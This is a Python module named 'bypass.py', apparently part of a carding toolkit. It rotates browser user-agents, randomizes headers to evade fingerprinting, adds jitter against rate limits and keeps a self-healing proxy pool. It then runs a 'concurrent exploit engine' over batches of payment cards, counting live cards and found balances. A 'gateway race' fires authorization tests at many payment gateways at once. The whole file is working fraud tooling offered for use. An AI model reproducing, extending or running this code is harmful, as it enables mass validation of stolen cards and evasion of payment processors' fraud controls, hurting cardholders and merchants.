#!/usr/bin/env python3
"""
bypass.py — BYPASS LAYER
Rate limit evasion, header randomization, UA rotation,
smart proxy pool with health tracking, concurrent exploit engine.
"""

import time
import random
import threading
import concurrent.futures
from collections import defaultdict

# ============================================================
# 1. USER-AGENT ROTATION
# ============================================================
_USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPad; CPU OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15',
    'Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 OPR/115.0.0.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36',
]

def random_ua():
    return random.choice(_USER_AGENTS)

def random_headers(extra=None):
    """Randomized headers to evade fingerprinting."""
    h = {
        'User-Agent': random_ua(),
        'Accept': random.choice([
            'application/json, text/plain, */*',
            'application/json',
            '*/*',
            'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        ]),
        'Accept-Language': random.choice([
            'en-US,en;q=0.9',
            'en-GB,en;q=0.9',
            'en-US,en;q=0.9,ms;q=0.8',
            'en;q=0.9',
            'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        ]),
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Cache-Control': random.choice(['no-cache', 'no-store', 'max-age=0']),
        'Sec-Fetch-Dest': random.choice(['empty', 'document']),
        'Sec-Fetch-Mode': random.choice(['cors', 'navigate']),
        'Sec-Fetch-Site': random.choice(['same-origin', 'cross-site', 'none']),
    }
    if extra:
        h.update(extra)
    return h

def jitter_delay(min_s=0.3, max_s=2.5):
    """Random delay to avoid rate limiting."""
    time.sleep(random.uniform(min_s, max_s))

def fast_delay():
    """Minimal delay for parallel requests."""
    time.sleep(random.uniform(0.05, 0.3))

# ============================================================
# 2. SMART PROXY POOL
# ============================================================
class ProxyPool:
    """
    Smart proxy pool with health tracking.
    - Round-robin with health-aware selection
    - Auto-disable proxies that fail repeatedly
    - Auto-recovery after cooldown
    - Thread-safe
    """
    def __init__(self):
        self._proxies = []
        self._index = 0
        self._lock = threading.Lock()
        # Health tracking: proxy -> {failures, last_fail, disabled_until}
        self._health = defaultdict(lambda: {'failures': 0, 'last_fail': 0, 'disabled_until': 0})

    def load(self, proxies):
        with self._lock:
            if isinstance(proxies, str):
                with open(proxies) as f:
                    self._proxies = [l.strip() for l in f if l.strip() and not l.startswith('#')]
            elif isinstance(proxies, list):
                self._proxies = list(proxies)
            else:
                self._proxies = []

    def get(self):
        """Get next healthy proxy (round-robin). Returns None if no proxies."""
        with self._lock:
            if not self._proxies:
                return None
            now = time.time()
            attempts = 0
            while attempts < len(self._proxies):
                p = self._proxies[self._index % len(self._proxies)]
                self._index += 1
                h = self._health[p]
                if h['disabled_until'] < now:
                    return p
                attempts += 1
            return self._proxies[self._index % len(self._proxies)]  # fallback

    def report_success(self, proxy):
        with self._lock:
            if proxy in self._health:
                self._health[proxy]['failures'] = 0

    def report_failure(self, proxy, cooldown=60):
        """Mark proxy as failed. After N failures, disable for cooldown seconds."""
        with self._lock:
            h = self._health[proxy]
            h['failures'] += 1
            h['last_fail'] = time.time()
            if h['failures'] >= 3:
                h['disabled_until'] = time.time() + cooldown * min(h['failures'], 10)

    @property
    def count(self):
        with self._lock:
            return len(self._proxies)

    @property
    def healthy_count(self):
        with self._lock:
            now = time.time()
            return sum(1 for p in self._proxies if self._health[p]['disabled_until'] < now)

    def stats(self):
        with self._lock:
            now = time.time()
            total = len(self._proxies)
            healthy = sum(1 for p in self._proxies if self._health[p]['disabled_until'] < now)
            disabled = total - healthy
            return {
                'total': total, 'healthy': healthy, 'disabled': disabled,
                'details': [
                    {'proxy': p, 'failures': self._health[p]['failures'],
                     'disabled': self._health[p]['disabled_until'] > now}
                    for p in self._proxies
                ]
            }

# Global proxy pool
PROXY_POOL = ProxyPool()

def load_proxies(proxy_file_or_list):
    PROXY_POOL.load(proxy_file_or_list)

def get_next_proxy():
    return PROXY_POOL.get()

# ============================================================
# 3. CONCURRENT EXPLOIT ENGINE
# ============================================================
def concurrent_exploit(cards, gateway='auto', creds_map=None, max_workers=5,
                       do_validate=True, do_bin=True, do_balance=True,
                       do_auth=True, do_ladder=True, do_browser=True,
                       ladder_hi=500, timeout=30, progress_cb=None,
                       use_bypass=True):
    """
    Run full_exploit on multiple cards concurrently.
    Thread pool with smart proxy rotation + rate limit bypass.
    """
    from core import full_exploit

    results = []
    results_lock = threading.Lock()
    completed = [0]

    def _process_one(card_data):
        i, c = card_data
        if use_bypass:
            jitter_delay(0.1, 0.8)

        def _cb(step, detail=None):
            if progress_cb:
                try:
                    progress_cb(i, len(cards), step, detail)
                except:
                    pass

        try:
            proxy = PROXY_POOL.get()
            r = full_exploit(
                c, gateway=gateway, creds_map=creds_map,
                proxy=proxy,
                do_validate=do_validate, do_bin=do_bin,
                do_balance=do_balance, do_auth=do_auth,
                do_ladder=do_ladder, do_browser=do_browser,
                ladder_hi=ladder_hi, timeout=timeout,
                progress_cb=_cb,
            )
            r['id'] = i
            with results_lock:
                results.append(r)
                completed[0] += 1
                if proxy:
                    PROXY_POOL.report_success(proxy)
        except Exception as e:
            proxy = PROXY_POOL.get()
            if proxy:
                PROXY_POOL.report_failure(proxy)
            with results_lock:
                results.append({
                    'id': i, 'status': 'ERROR', 'error': str(e),
                    'card_masked': str(c)[:15] + '***',
                })
                completed[0] += 1

    t0 = time.time()
    indexed = list(enumerate(cards, 1))

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = [executor.submit(_process_one, item) for item in indexed]
        concurrent.futures.wait(futures)

    elapsed = round((time.time() - t0) * 1000)
    results.sort(key=lambda r: r.get('id', 0))

    summary = {
        'total': len(results),
        'balance_found': sum(1 for r in results if r.get('status') == 'BALANCE_FOUND'),
        'live': sum(1 for r in results if r.get('status') == 'LIVE'),
        'declined': sum(1 for r in results if r.get('status') == 'DECLINED'),
        'validated': sum(1 for r in results if r.get('status') == 'VALIDATED'),
        'invalid': sum(1 for r in results if r.get('status') == 'INVALID'),
        'no_creds': sum(1 for r in results if r.get('status') == 'NO_CREDS'),
        'no_balance': sum(1 for r in results if r.get('status') == 'NO_BALANCE'),
        'error': sum(1 for r in results if r.get('status') == 'ERROR'),
        'parse_error': sum(1 for r in results if r.get('status') == 'PARSE_ERROR'),
        'total_balance': sum(r.get('balance', 0) or 0 for r in results),
        'elapsed_ms': elapsed,
        'avg_ms': round(elapsed / max(len(results), 1)),
        'workers': max_workers,
        'proxy_pool': PROXY_POOL.stats() if PROXY_POOL.count else None,
    }
    return {'results': results, 'summary': summary, 'elapsed_ms': elapsed}


# ============================================================
# 4. MULTI-GATEWAY RACE MODE
# ============================================================
def gateway_race(card, creds_map, amount=None):
    """
    Send auth to ALL gateways simultaneously. First LIVE wins.
    If all DECLINED, report that. If all NO_CREDS, report that.
    """
    from core import parse_card, auth_test, has_valid_creds, GATEWAY_AUTH, GATEWAY_DEFAULT_AMOUNT

    parsed = parse_card(card) if isinstance(card, str) else card
    if not parsed:
        return {'status': 'BAD_FORMAT'}

    results = []
    results_lock = threading.Lock()
    winner = [None]

    def _try_gw(gw_name):
        cfg = creds_map.get(gw_name, {})
        if not has_valid_creds(cfg):
            with results_lock:
                results.append({'gateway': gw_name, 'status': 'NO_CREDS'})
            return
        try:
            amt = amount or GATEWAY_DEFAULT_AMOUNT.get(gw_name, 1)
            r = auth_test(parsed, gw_name, cfg, amount=amt)
            r['gateway'] = gw_name
            with results_lock:
                results.append(r)
                if r.get('status') == 'LIVE' and winner[0] is None:
                    winner[0] = r
        except Exception as e:
            with results_lock:
                results.append({'gateway': gw_name, 'status': 'ERROR', 'error': str(e)})

    threads = []
    for gw in creds_map:
        t = threading.Thread(target=_try_gw, args=(gw,))
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=30)

    if winner[0]:
        winner[0]['all_results'] = results
        return winner[0]

    # Find best non-NO_CREDS result
    non_creds = [r for r in results if r.get('status') != 'NO_CREDS']
    if non_creds:
        best = non_creds[0]
        best['all_results'] = results
        return best

    return {'status': 'NO_CREDS', 'all_results': results, 'gateways_tried': list(creds_map.keys())}
